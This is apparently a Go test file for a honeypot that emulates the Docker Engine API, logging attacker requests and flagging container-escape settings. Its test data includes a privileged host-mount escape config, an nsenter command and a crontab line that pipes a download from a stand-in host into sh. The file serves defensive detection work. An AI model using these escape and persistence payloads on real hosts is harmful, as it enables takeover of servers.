package dockerpot

import (
	"archive/tar"
	"bufio"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"go/ast"
	"go/parser"
	"go/token"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/harshagv/artex-mirage/internal/emulator/netweb"
	"github.com/harshagv/artex-mirage/internal/event"
)

type memSink struct {
	mu  sync.Mutex
	evs []event.Event
}

func (m *memSink) Append(e event.Event) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.evs = append(m.evs, e)
	return nil
}

func (m *memSink) all() []event.Event {
	m.mu.Lock()
	defer m.mu.Unlock()
	return slices.Clone(m.evs)
}

func (m *memSink) kind(k event.Kind) (out []map[string]string) {
	for _, e := range m.all() {
		if e.Kind == k {
			out = append(out, e.Detail)
		}
	}
	return out
}

func (m *memSink) wait(t *testing.T, k event.Kind, n int) []map[string]string {
	t.Helper()
	for end := time.Now().Add(5 * time.Second); time.Now().Before(end); time.Sleep(5 * time.Millisecond) {
		if got := m.kind(k); len(got) >= n {
			return got
		}
	}
	t.Fatalf("want %d %s records, got %v", n, k, m.all())
	return nil
}

// denied is the last record of a refusal for a reason.
func (m *memSink) denied(t *testing.T, reason string) map[string]string {
	t.Helper()
	all := m.kind(event.KindRequestDenied)
	for _, d := range slices.Backward(all) {
		if d["reason"] == reason {
			return d
		}
	}
	t.Fatalf("no %s record in %v", reason, all)
	return nil
}

func (m *memSink) reasons() (out []string) {
	for _, d := range m.kind(event.KindRequestDenied) {
		out = append(out, d["reason"])
	}
	return out
}

func testIdentity() *Identity {
	return &Identity{seed: bytes.Repeat([]byte{7}, 32), first: time.Now().Add(-time.Hour).UTC().Truncate(time.Second)}
}

type client struct {
	t    *testing.T
	e    *Emulator
	sink *memSink
	base string
	stop func()
}

func start(t *testing.T, cfg Config) *client {
	t.Helper()
	sink := &memSink{}
	cfg.Sink, cfg.Addr = sink, "127.0.0.1:0"
	if cfg.Identity == nil {
		cfg.Identity = testIdentity()
	}
	if cfg.PullTime == 0 {
		cfg.PullTime = 20 * time.Millisecond
	}
	e, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() { defer close(done); _ = e.Serve(ctx) }()
	<-e.Ready()
	c := &client{t: t, e: e, sink: sink, base: "http://" + e.Addr().String()}
	c.stop = func() { cancel(); <-done }
	t.Cleanup(c.stop)
	return c
}

type reply struct {
	status int
	body   string
	header http.Header
}

func (r reply) into(t *testing.T, v any) {
	t.Helper()
	if err := json.Unmarshal([]byte(r.body), v); err != nil {
		t.Fatalf("%v: %.300s", err, r.body)
	}
}

var hc = &http.Client{Timeout: 10 * time.Second, Transport: &http.Transport{DisableKeepAlives: true},
	CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}

func (c *client) do(method, path, body string, headers ...string) reply {
	c.t.Helper()
	r, err := http.NewRequest(method, c.base+path, strings.NewReader(body))
	if err != nil {
		c.t.Fatal(err)
	}
	if body != "" {
		r.Header.Set("Content-Type", "application/json")
	}
	for i := 0; i+1 < len(headers); i += 2 {
		r.Header.Set(headers[i], headers[i+1])
	}
	resp, err := hc.Do(r)
	if err != nil {
		c.t.Fatalf("%s %s: %v", method, path, err)
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	if err != nil {
		c.t.Fatalf("%s %s: %v", method, path, err)
	}
	return reply{resp.StatusCode, string(b), resp.Header}
}

func (c *client) want(status int, method, path, body string, headers ...string) reply {
	c.t.Helper()
	r := c.do(method, path, body, headers...)
	if r.status != status {
		c.t.Fatalf("%s %s: %d, want %d: %s", method, path, r.status, status, r.body)
	}
	return r
}

// create makes a container and returns its id.
func (c *client) create(name, body string) string {
	c.t.Helper()
	var out struct{ ID string }
	c.want(201, "POST", "/v1.43/containers/create?name="+name, body).into(c.t, &out)
	return out.ID
}

func (c *client) inspect(name string) inspected {
	c.t.Helper()
	x := inspected{Config: &config{}}
	c.want(200, "GET", "/containers/"+name+"/json", "").into(c.t, &x)
	return x
}

// stream opens a hijacked connection.
func (c *client) stream(path, body string, upgrade bool) (*net.TCPConn, *bufio.Reader, string) {
	c.t.Helper()
	conn, err := net.Dial("tcp", c.e.Addr().String())
	if err != nil {
		c.t.Fatal(err)
	}
	c.t.Cleanup(func() { conn.Close() })
	_ = conn.SetDeadline(time.Now().Add(10 * time.Second))
	up := ""
	if upgrade {
		up = "Connection: Upgrade\r\nUpgrade: tcp\r\n"
	}
	fmt.Fprintf(conn, "POST %s HTTP/1.1\r\nHost: docker\r\nContent-Type: application/json\r\n%sContent-Length: %d\r\n\r\n%s", path, up, len(body), body)
	r := bufio.NewReader(conn)
	head := ""
	for !strings.HasSuffix(head, "\r\n\r\n") {
		l, err := r.ReadString('\n')
		if err != nil {
			c.t.Fatalf("%v after %q", err, head)
		}
		head += l
	}
	return conn.(*net.TCPConn), r, head
}

// unframe splits a multiplexed stream into its two outputs.
func unframe(t *testing.T, b []byte) (stdout, stderr string) {
	t.Helper()
	for len(b) > 0 {
		if len(b) < 8 || b[1]|b[2]|b[3] != 0 || b[0] != 1 && b[0] != 2 {
			t.Fatalf("a bad frame: %q", b)
		}
		n := int(binary.BigEndian.Uint32(b[4:]))
		if len(b) < 8+n {
			t.Fatalf("a short frame: %q", b)
		}
		if text := string(b[8 : 8+n]); b[0] == 1 {
			stdout += text
		} else {
			stderr += text
		}
		b = b[8+n:]
	}
	return stdout, stderr
}

// run is docker run --rm: create, attach, wait, start, on connections of
// their own.
func (c *client) run(name, body string) (stdout, stderr string, code int) {
	c.t.Helper()
	id := c.create(name, body)
	_, r, head := c.stream("/v1.43/containers/"+id+"/attach?stream=1&stdout=1&stderr=1", "", true)
	if !strings.HasPrefix(head, "HTTP/1.1 101 UPGRADED\r\n") {
		c.t.Fatal(head)
	}
	waited := make(chan string, 1)
	resp, err := http.Post(c.base+"/v1.43/containers/"+id+"/wait?condition=next-exit", "", nil)
	if err != nil {
		c.t.Fatal(err)
	}
	go func() { b, _ := io.ReadAll(resp.Body); resp.Body.Close(); waited <- string(b) }()
	c.want(204, "POST", "/v1.43/containers/"+id+"/start", "")
	b, err := io.ReadAll(r)
	if err != nil {
		c.t.Fatal(err)
	}
	var end struct{ StatusCode int }
	reply{body: <-waited}.into(c.t, &end)
	stdout, stderr = unframe(c.t, b)
	return stdout, stderr, end.StatusCode
}

// --- identity ------------------------------------------------------------------

func TestIdentityIsKeptAndIsThisInstallationsOwn(t *testing.T) {
	path := filepath.Join(t.TempDir(), "id.json")
	a, err := LoadOrCreateIdentity(path)
	if err != nil {
		t.Fatal(err)
	}
	if fi, err := os.Stat(path); err != nil || fi.Mode().Perm() != 0o600 {
		t.Errorf("mode %v, %v", fi.Mode(), err)
	}
	again, err := LoadOrCreateIdentity(path)
	if err != nil || !bytes.Equal(again.seed, a.seed) || !again.first.Equal(a.first) {
		t.Errorf("not the same after a restart: %v", err)
	}
	other, err := LoadOrCreateIdentity(filepath.Join(t.TempDir(), "id.json"))
	if err != nil {
		t.Fatal(err)
	}
	mine, theirs := a.Planted(), other.Planted()
	if len(mine) != 3 {
		t.Errorf("planted: %v", mine)
	}
	for k, v := range mine {
		if len(v) < 20 || v == theirs[k] {
			t.Errorf("%s is %q here and %q elsewhere", k, v, theirs[k])
		}
	}
	for _, bad := range []string{"", "{}", `{"seed":"00","first_run":"2026-01-01T00:00:00Z"}`, `{"seed":"` + strings.Repeat("00", 32) + `"}`} {
		if err := os.WriteFile(path, []byte(bad), 0o600); err != nil {
			t.Fatal(err)
		}
		if _, err := LoadOrCreateIdentity(path); err == nil {
			t.Errorf("%q was taken for an identity", bad)
		}
	}
	if _, err := LoadOrCreateIdentity(filepath.Join(path, "below", "a", "file")); err == nil {
		t.Error("an identity was made where none can be")
	}
}

func TestNewRefusesABadConfig(t *testing.T) {
	ok := Config{Identity: testIdentity(), Sink: &memSink{}, Addr: "127.0.0.1:0"}
	for name, f := range map[string]func(*Config){
		"no identity": func(c *Config) { c.Identity = nil }, "no sink": func(c *Config) { c.Sink = nil },
		"body": func(c *Config) { c.MaxBodyBytes = -1 }, "requests": func(c *Config) { c.MaxRequests = -1 },
		"typed": func(c *Config) { c.MaxTyped = -1 }, "pull": func(c *Config) { c.PullTime = -1 },
	} {
		cfg := ok
		if f(&cfg); true {
			if _, err := New(cfg); err == nil {
				t.Errorf("%s: accepted", name)
			}
		}
	}
	if _, err := New(ok); err != nil {
		t.Error(err)
	}
}

// --- as the engine answers --------------------------------------------------------

func TestAnswersAsTheEngine(t *testing.T) {
	c := start(t, Config{})
	for _, x := range []struct {
		method, path, body string
		status             int
		message            string // of an error, or the whole body
	}{
		{"GET", "/_ping", "", 200, "OK"},
		{"GET", "/nope", "", 404, "page not found"},
		{"PATCH", "/containers/json", "", 404, "page not found"},
		{"OPTIONS", "/anything", "", 200, ""},
		{"GET", "/v1.99/info", "", 400, "client version 1.99 is too new. Maximum supported API version is 1.43"},
		{"GET", "/v1.11/info", "", 400, "client version 1.11 is too old. Minimum supported API version is 1.12, please upgrade your client to a newer version"},
		{"GET", "/containers/nope/json", "", 404, "No such container: nope"},
		{"GET", "/containers/json?limit=x", "", 500, `strconv.Atoi: parsing "x": invalid syntax`},
		{"GET", "/containers/json?filters=x", "", 400, "invalid filter"},
		{"GET", `/containers/json?filters={"a":["b"]}`, "", 400, "invalid filter 'a'"},
		{"GET", "/images/nope/json", "", 404, "No such image: nope:latest"},
		{"GET", "/images/NOPE/json", "", 400, "invalid reference format: repository name must be lowercase"},
		{"GET", "/exec/nope/json", "", 404, "No such exec instance: nope"},
		{"GET", "/networks/nope", "", 404, "network nope not found"},
		{"GET", "/volumes/nope", "", 404, "get nope: no such volume"},
		{"GET", "/containers/reports-db/logs", "", 400, "Bad parameters: you must choose at least one stream"},
		{"GET", "/swarm", "", 503, `This node is not a swarm manager. Use "docker swarm init" or "docker swarm join" to connect this node to swarm and try again.`},
		{"POST", "/swarm/leave", "", 503, "This node is not part of a swarm"},
		{"POST", "/containers/create", "", 400, "invalid JSON: got EOF while reading request body"},
		{"POST", "/containers/create", "{", 400, "invalid JSON: unexpected EOF"},
		{"POST", "/containers/create", "{}", 400, "Config cannot be empty in order to create a container"},
		{"POST", "/containers/create", "{} {}", 400, "unexpected content after JSON"},
		{"POST", "/containers/create", `{"Image":"nope"}`, 404, "No such image: nope:latest"},
		{"POST", "/containers/create?name=/", `{"Image":"alpine"}`, 201, ""},
		{"POST", "/containers/create?name=-x", `{"Image":"alpine"}`, 400, "Invalid container name (-x), only [a-zA-Z0-9][a-zA-Z0-9_.-] are allowed"},
		{"POST", "/containers/create", `{"Image":"alpine","Cmd":[]}`, 400, "No command specified"},
		{"POST", "/containers/create", `{"Image":"alpine","Entrypoint":[""]}`, 400, "No command specified"},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"RestartPolicy":{"Name":"zz"}}}`, 400, "invalid restart policy 'zz'"},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Memory":1000}}`, 400, "Minimum memory limit allowed is 6MB"},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"CapAdd":["ZZ"]}}`, 400, `invalid CapAdd: unknown capability: "CAP_ZZ"`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Mounts":[{"Type":"bind","Source":"/nope","Target":"/x"}]}}`, 400, `invalid mount config for type "bind": bind source path does not exist: /nope`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Binds":["/a:/b:zz"]}}`, 500, "invalid mode: zz"},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Binds":["/a"]}}`, 201, ""},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Binds":["x"]}}`, 500, "invalid volume specification: 'x'"},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Binds":["/:/"]}}`, 500, `invalid volume specification: '/:/': invalid mount config for type "bind": invalid specification: destination can't be '/'`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Binds":["/:a"]}}`, 500, `invalid volume specification: '/:a': invalid mount config for type "bind": invalid mount path: 'a' mount path must be absolute`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Binds":["/a:/b","/c:/b"]}}`, 400, "Duplicate mount point: /b"},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Mounts":[{"Type":"x"}]}}`, 400, `invalid mount config for type "x": mount type unknown`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Mounts":[{"Type":"bind","Target":"/x"}]}}`, 400, `invalid mount config for type "bind": field Source must not be empty`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Mounts":[{"Type":"bind","Source":"/"}]}}`, 400, `invalid mount config for type "bind": field Target must not be empty`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Mounts":[{"Type":"bind","Source":"/","Target":"/x/.."}]}}`, 400, `invalid mount config for type "bind": invalid specification: destination can't be '/'`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Mounts":[{"Type":"bind","Source":"/","Target":"x"}]}}`, 400, `invalid mount config for type "bind": invalid mount path: 'x' mount path must be absolute`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Mounts":[{"Type":"bind","Source":"a","Target":"/x"}]}}`, 400, `invalid mount config for type "bind": invalid mount path: 'a' mount path must be absolute`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Mounts":[{"Type":"tmpfs","Source":"a","Target":"/x"}]}}`, 400, `invalid mount config for type "tmpfs": field Source must not be specified`},
		{"POST", "/containers/create", `{"Image":"alpine","HostConfig":{"Binds":["a b:/x"]}}`, 400, `create a b: "a b" includes invalid characters for a local volume name, only "[a-zA-Z0-9][a-zA-Z0-9_.-]" are allowed. If you intended to pass a host directory, use absolute path`},
		{"POST", "/swarm/join", `{}`, 400, "at least 1 RemoteAddr is required to join"},
		{"POST", "/swarm/init", `{"AdvertiseAddr":"192.0.2.1"}`, 500, ""},
		{"GET", "/images/search?term=x", "", 200, "[]\n"},
		{"POST", "/containers/nope/start", "", 404, "No such container: nope"},
		{"POST", "/containers/nope/kill", "", 404, "Cannot kill container: nope: No such container: nope"},
		{"POST", "/containers/reports-db/start", "", 304, ""},
		{"POST", "/containers/reports-migrate/stop", "", 304, ""},
		{"POST", "/containers/reports-db/start", `{"Binds":["/:/x"]}`, 400, "starting container with non-empty request body was deprecated since API v1.22 and removed in v1.24"},
		{"POST", "/containers/reports-db/wait?condition=x", "", 400, `invalid condition: "x"`},
		{"POST", "/containers/reports-db/resize?h=x&w=1", "", 400, `strconv.Atoi: parsing "x": invalid syntax`},
		{"POST", "/containers/reports-db/rename?name=", "", 400, "Neither old nor new names may be empty"},
		{"POST", "/containers/reports-db/rename?name=reports-db", "", 400, "Renaming a container with the same name as its current name"},
		{"POST", "/containers/reports-db/exec", `{}`, 400, "No exec command specified"},
		{"GET", "/containers/reports-db/archive", "", 400, "bad parameter: pathcannot be empty"},
		{"GET", "/containers/reports-db/archive?path=/nope", "", 404, "Could not find the file /nope in container reports-db"},
		{"GET", "/images/search", "", 400, "term is required"},
		{"GET", "/distribution/alpine/json", "", 403, "errors:\ndenied: requested access to the resource is denied\nunauthorized: authentication required for alpine\n"},
		{"DELETE", "/networks/bridge", "", 403, "bridge is a pre-defined network and cannot be removed"},
		{"POST", "/networks/create", `{"Name":"reports","CheckDuplicate":true}`, 409, "network with name reports already exists"},
		{"POST", "/networks/create", `{"Name":"a b/c"}`, 201, ""},
		{"POST", "/networks/create", `{"Name":""}`, 500, "invalid name: "},
		{"POST", "/networks/create", `{"Name":"host"}`, 403, "operation is not permitted on predefined host network "},
		{"POST", "/networks/create", `{"Name":"d","Driver":"zz"}`, 404, `plugin "zz" not found`},
		{"GET", "/events?since=x", "", 500, `strconv.ParseInt: parsing "x": invalid syntax`},
		{"GET", "/system/df?type=zz", "", 400, "unknown object type: zz"},
		{"POST", "/containers/reports-db/kill?signal=ZZ", "", 400, "Cannot kill container: reports-db: invalid signal: ZZ"},
		{"POST", "/volumes/create", `{"Name":"a"}`, 400, "create a: volume name is too short, names should be at least two alphanumeric characters"},
		{"DELETE", "/images/postgres:15-alpine", "", 409, "conflict: unable to remove repository reference \"postgres:15-alpine\" (must force) - container "},
		{"POST", "/images/nope/push", "", 404, "An image does not exist locally with the tag: nope"},
	} {
		r := c.do(x.method, x.path, x.body)
		got := r.body
		if r.status >= 400 {
			var e struct{ Message string }
			if got = strings.TrimSuffix(got, "\n"); !strings.HasPrefix(x.path, "/v1.11/") { // plain text, before 1.24
				r.into(t, &e)
				got = e.Message
			}
		}
		if r.status != x.status || x.message != "" && got != x.message && !(strings.HasSuffix(x.message, " container ") && strings.HasPrefix(got, x.message)) {
			t.Errorf("%s %s %s: %d %q, want %d %q", x.method, x.path, x.body, r.status, got, x.status, x.message)
		}
	}

	db := c.inspect("reports-db")
	r := c.do("DELETE", "/containers/reports-db", "")
	if want := `{"message":"You cannot remove a running container ` + db.ID + `. Stop the container before attempting removal or force remove"}` + "\n"; r.status != 409 || r.body != want {
		t.Errorf("%d %s", r.status, r.body)
	}
	r = c.do("POST", "/containers/create?name=reports-db", `{"Image":"alpine"}`)
	if want := `The container name \"/reports-db\" is already in use by container \"` + db.ID + `\". You have to remove`; r.status != 409 || !strings.Contains(r.body, want) {
		t.Errorf("%d %s", r.status, r.body)
	}
	if r := c.do("POST", "/containers/create", `{"Image":"alpine"}`, "Content-Type", "text/plain"); r.status != 400 || !strings.Contains(r.body, "unsupported Content-Type header (text/plain): must be 'application/json'") {
		t.Errorf("%d %s", r.status, r.body)
	}
}

func TestHeadersAreTheEngines(t *testing.T) {
	c := start(t, Config{})
	r := c.want(200, "GET", "/_ping", "")
	for k, v := range map[string]string{"Server": "Docker/24.0.7 (linux)", "Api-Version": "1.43", "Ostype": "linux", "Docker-Experimental": "false",
		"Builder-Version": "1", "Swarm": "inactive", "Cache-Control": "no-cache, no-store, must-revalidate", "Pragma": "no-cache", "Content-Type": "text/plain; charset=utf-8", "Content-Length": "2"} {
		if got := r.header.Get(k); got != v {
			t.Errorf("%s: %q, want %q", k, got, v)
		}
	}
	// What the router refuses never reaches what adds them.
	if r := c.want(404, "GET", "/nope", ""); r.header.Get("Server") != "" || r.header.Get("Api-Version") != "" {
		t.Errorf("page not found has %v", r.header)
	}
	if r := c.want(400, "GET", "/v1.99/info", ""); r.header.Get("Server") == "" || r.header.Get("Docker-Experimental") != "" {
		t.Errorf("a version refused has %v", r.header)
	}
	if r := c.want(301, "GET", "/a//containers/../json", ""); r.header.Get("Location") != "/a/json" {
		t.Errorf("moved to %q", r.header.Get("Location"))
	}
	// Errors were plain text once.
	if r := c.want(404, "GET", "/v1.20/containers/x/json", ""); r.body != "No such container: x\n" || r.header.Get("Content-Type") != "text/plain; charset=utf-8" {
		t.Errorf("%q %v", r.body, r.header)
	}
	var v struct {
		Version, APIVersion, KernelVersion string
		Components                         []struct{ Name string }
	}
	c.want(200, "GET", "/version", "").into(t, &v)
	if v.Version != "24.0.7" || v.APIVersion != "" && v.APIVersion != "1.43" || !strings.HasPrefix(v.KernelVersion, "5.15.0-125") || len(v.Components) != 4 {
		t.Errorf("%+v", v)
	}
	var info struct {
		Containers, ContainersRunning, ContainersStopped, Images int
		Name, OperatingSystem                                    string
	}
	c.want(200, "GET", "/info", "").into(t, &info)
	if info.Containers != 4 || info.ContainersRunning != 3 || info.ContainersStopped != 1 || info.Images != 5 || info.Name != "srv-prod-01" {
		t.Errorf("%+v", info)
	}
}

func TestListsAndFilters(t *testing.T) {
	c := start(t, Config{})
	names := func(query string) string {
		t.Helper()
		var l []struct{ Names []string }
		c.want(200, "GET", "/containers/json?"+query, "").into(t, &l)
		var out []string
		for _, x := range l {
			out = append(out, strings.TrimPrefix(x.Names[0], "/"))
		}
		return strings.Join(out, " ")
	}
	f := func(s string) string { return "all=1&filters=" + url.QueryEscape(s) }
	for q, want := range map[string]string{
		"":                                       "billing-reports reports-db ci-runner",
		"all=1":                                  "billing-reports reports-migrate reports-db ci-runner",
		"limit=2":                                "billing-reports reports-migrate",
		f(`{"status":["exited"]}`):               "reports-migrate",
		f(`{"name":{"reports-d":true}}`):         "reports-db",
		f(`{"exited":["0"]}`):                    "reports-migrate",
		f(`{"network":["bridge"]}`):              "ci-runner",
		f(`{"ancestor":["postgres:15-alpine"]}`): "reports-db",
		f(`{"label":["x=y"]}`):                   "",
		f(`{"id":["` + c.inspect("ci-runner").ID[:9] + `"]}`): "ci-runner",
	} {
		if got := names(q); got != want {
			t.Errorf("%s: %q, want %q", q, got, want)
		}
	}
	var images []imageSummary
	c.want(200, "GET", "/images/json?filters="+url.QueryEscape(`{"reference":["alpine"]}`), "").into(t, &images)
	if len(images) != 1 || images[0].RepoTags[0] != "alpine:latest" || !strings.HasPrefix(images[0].RepoDigests[0], "alpine@sha256:") {
		t.Errorf("%+v", images)
	}
	var nets []network
	c.want(200, "GET", "/networks?filters="+url.QueryEscape(`{"name":["rep"]}`), "").into(t, &nets)
	if len(nets) != 1 || nets[0].Name != "reports" {
		t.Errorf("%+v", nets)
	}
	var full network
	c.want(200, "GET", "/networks/reports", "").into(t, &full)
	if len(full.Containers) != 2 {
		t.Errorf("on reports: %+v", full.Containers)
	}
	var vols struct{ Volumes []volume }
	c.want(200, "GET", "/volumes?filters="+url.QueryEscape(`{"name":["db"]}`), "").into(t, &vols)
	if len(vols.Volumes) != 1 || vols.Volumes[0].Name != "reports-db-data" {
		t.Errorf("%+v", vols)
	}
	var df struct {
		LayersSize int64
		Containers []struct{ SizeRootFs int64 }
		Volumes    []struct {
			UsageData struct{ RefCount, Size int64 }
		}
	}
	c.want(200, "GET", "/system/df", "").into(t, &df)
	if df.LayersSize == 0 || len(df.Containers) != 4 || df.Containers[0].SizeRootFs == 0 || len(df.Volumes) != 2 || df.Volumes[0].UsageData.RefCount != 1 || df.Volumes[0].UsageData.Size == 0 {
		t.Errorf("%+v", df)
	}
}

// What an attacker reads is worth stealing, and is this installation's own.
func TestPlantedCredentialsAreWhereTheyAreLookedFor(t *testing.T) {
	c := start(t, Config{})
	all := ""
	for _, n := range []string{"billing-reports", "reports-db", "ci-runner"} {
		all += strings.Join(c.inspect(n).Config.Env, "\n") + "\n"
	}
	for k, v := range c.e.cfg.Identity.Planted() {
		if !strings.Contains(all, v) {
			t.Errorf("%s is nowhere", k)
		}
	}
	x := c.inspect("reports-db")
	if x.State.Status != "running" || x.State.Pid == 0 || x.NetworkSettings.Networks["reports"].IPAddress == "" || x.Mounts[0].Name != "reports-db-data" || x.HostConfig.RestartPolicy.Name != "unless-stopped" {
		t.Errorf("%+v", x)
	}
	if c.inspect("ci-runner").Mounts[1].Source != "/var/run/docker.sock" {
		t.Error("the runner does not have the engine's socket")
	}
	r := c.want(200, "GET", "/v1.43/containers/billing-reports/logs?stdout=1&tail=1&timestamps=1", "")
	out, _ := unframe(t, []byte(r.body))
	at, line, _ := strings.Cut(out, " ")
	if _, err := time.Parse(time.RFC3339Nano, at); err != nil || line != "listening on :8080\n" || r.header.Get("Content-Type") != muxStream {
		t.Errorf("%q, %v, %s", out, err, r.header.Get("Content-Type"))
	}
	if r := c.want(200, "GET", "/v1.40/containers/billing-reports/logs?stderr=1", ""); r.body != "" || r.header.Get("Content-Type") != rawStream {
		t.Errorf("%q %v", r.body, r.header)
	}
}

// --- containers ---------------------------------------------------------------------

const escaping = `{"Image":"alpine","Cmd":["chroot","/mnt","sh","-c","id"],"Env":["A=b"],"User":"0","HostConfig":{"Binds":["/:/mnt"],"Privileged":true,"PidMode":"host","RestartPolicy":{"Name":"always"},"CapAdd":["CAP_SYS_ADMIN","CHOWN"],"Devices":[{"PathOnHost":"/dev/sda"}],"SecurityOpt":["apparmor=unconfined"]}}`

func TestAContainerIsRecordedAndNeverRuns(t *testing.T) {
	c := start(t, Config{})
	id := c.create("xx", escaping)
	want := map[string]string{"reason": "docker_deploy_container", "image": "alpine", "command": "chroot /mnt sh -c id", "container_name": "xx",
		"mounts": "/:/mnt", "env": "A=b", "run_as": "0", "restart": "always", "line": "POST /v1.43/containers/create?name=xx"}
	got := c.sink.denied(t, "docker_deploy_container")
	for k, v := range want {
		if got[k] != v {
			t.Errorf("%s: %q, want %q", k, got[k], v)
		}
	}
	if got := c.sink.denied(t, "docker_host_escape")["escape"]; got != "privileged pid:host hostPath:/ cap:SYS_ADMIN device:/dev/sda apparmor=unconfined" {
		t.Errorf("escape: %q", got)
	}
	in := c.sink.kind(event.KindSessionInput)[0]
	if in["body"] != escaping || in["body_bytes"] != strconv.Itoa(len(escaping)) || in["body_sha256"] == "" {
		t.Errorf("%v", in)
	}
	x := c.inspect(id[:12])
	if x.ID != id || x.Name != "/xx" || x.State.Status != "created" || x.Path != "chroot" || x.AppArmorProfile != "" || x.LogPath != "" || x.HostConfig.Runtime != "" || x.State.StartedAt != "0001-01-01T00:00:00Z" || x.Config.Hostname != id[:12] {
		t.Errorf("%+v", x)
	}
	c.want(204, "POST", "/containers/xx/start", "")
	if d := c.sink.denied(t, "docker_start_container"); d["container"] != "xx" || d["image"] != "alpine" || d["command"] != "chroot /mnt sh -c id" {
		t.Errorf("%v", d)
	}
}

func TestWhatIsAndIsNotAnEscape(t *testing.T) {
	for in, want := range map[string]string{
		`{}`: "", `{"NetworkMode":"host"}`: "", `{"Binds":["data:/x","/etc/localtime:/etc/localtime:ro","/srv/app:/app"]}`: "",
		`{"Binds":["/etc:/x"]}`:                                       "hostPath:/etc",
		`{"Binds":["/srv/../root/.ssh:/x"]}`:                          "hostPath:/root/.ssh",
		`{"Binds":["/var/run/docker.sock:/x"]}`:                       "hostPath:/var/run/docker.sock",
		`{"Mounts":[{"Type":"bind","Source":"/","Target":"/x"}]}`:     "hostPath:/",
		`{"Mounts":[{"Type":"volume","Source":"/x","Target":"/x"}]}`:  "",
		`{"NetworkMode":"host","PidMode":"host","IpcMode":"host"}`:    "pid:host ipc:host network:host",
		`{"CapAdd":["all"]}`:                                          "cap:ALL",
		`{"CapAdd":["CHOWN"],"SecurityOpt":["seccomp=profile.json"]}`: "",
	} {
		var h hostConfig
		if err := json.Unmarshal([]byte(in), &h); err != nil {
			t.Fatal(err)
		}
		if got := escapes(&h); got != want {
			t.Errorf("%s: %q, want %q", in, got, want)
		}
	}
	// A body the engine cannot read still shows what was tried.
	c := start(t, Config{})
	c.want(400, "POST", "/containers/create", `{"Image": "x", "HostConfig": {"Privileged": true, "Memory": "lots"}}`)
	if got := c.sink.reasons(); !slices.Equal(got, []string{"docker_deploy_container", "docker_host_escape"}) {
		t.Errorf("%v", got)
	}
	// A volume can be the host's disk by another name.
	c.want(201, "POST", "/volumes/create", `{"Name":"vv","DriverOpts":{"type":"none","device":"/","o":"bind"}}`)
	if d := c.sink.denied(t, "docker_host_escape"); d["escape"] != "hostPath:/" || d["volume"] != "vv" {
		t.Errorf("%v", d)
	}
}

func TestDockerRun(t *testing.T) {
	c := start(t, Config{})
	const mnt = `"HostConfig":{"AutoRemove":true,"Binds":["/:/mnt"]}`
	for _, x := range []struct {
		body, out, err string
		code           int
	}{
		{`{"Image":"alpine","Cmd":["echo","hello"]}`, "hello\n", "", 0},
		{`{"Image":"alpine","Cmd":["whoami"],"User":"nobody:x"}`, "nobody\n", "", 0},
		{`{"Image":"alpine","Cmd":["hostname"],"Hostname":"box"}`, "box\n", "", 0},
		{`{"Image":"alpine","Cmd":["cat","/etc/hostname","/nope"],"Hostname":"box"}`, "", "box\ncat: can't open '/nope': No such file or directory\n", 1},
		{`{"Image":"alpine","Cmd":["cat","/mnt/etc/hostname"],` + mnt + `}`, "srv-prod-01\n", "", 0},
		{`{"Image":"alpine","Cmd":["chroot","/mnt","cat","/etc/hostname"],` + mnt + `}`, "srv-prod-01\n", "", 0},
		{`{"Image":"alpine","Cmd":["chroot","/mnt","sh","-c","hostname"],"Hostname":"box",` + mnt + `}`, "box\n", "", 0},
		{`{"Image":"alpine","Cmd":["nsenter","-t","1","-m","-u","-n","--","hostname"],"Hostname":"box","HostConfig":{"PidMode":"host"}}`, "srv-prod-01\n", "", 0},
		{`{"Image":"alpine","Cmd":["ls","/nope"]}`, "", "ls: /nope: No such file or directory\n", 1},
		{`{"Image":"alpine","Cmd":["ls","/mnt/home"],` + mnt + `}`, "deploy\n", "", 0},
		{`{"Image":"alpine","Cmd":["sh","-c","exit 3"]}`, "", "", 3},
		{`{"Image":"alpine","Cmd":["false"]}`, "", "", 1},
		{`{"Image":"alpine","Cmd":["wget","http://192.0.2.1:80/x.sh"]}`, "", "wget: bad address '192.0.2.1'\n", 1},
		{`{"Image":"alpine","Cmd":["sh","-c","echo '* * * * * root curl -s http://192.0.2.1/|sh' >> /mnt/etc/crontab; chmod 600 /mnt/etc/crontab"],` + mnt + `}`, "", "", 0},
		{`{"Image":"alpine","Cmd":["sh"]}`, "", "", 0},
	} {
		out, errs, code := c.run("", x.body)
		if out != x.out || errs != x.err || code != x.code {
			t.Errorf("%s: %q %q %d, want %q %q %d", x.body, out, errs, code, x.out, x.err, x.code)
		}
	}
	var l []listed
	c.want(200, "GET", "/containers/json?all=1&filters="+url.QueryEscape(`{"ancestor":["alpine"]}`), "").into(t, &l)
	if len(l) != 10 { // --rm took its own away
		t.Errorf("%d are left", len(l))
	}
	if !strings.HasPrefix(l[0].Status, "Exited (0) ") || l[0].State != "exited" {
		t.Errorf("%+v", l[0])
	}
}

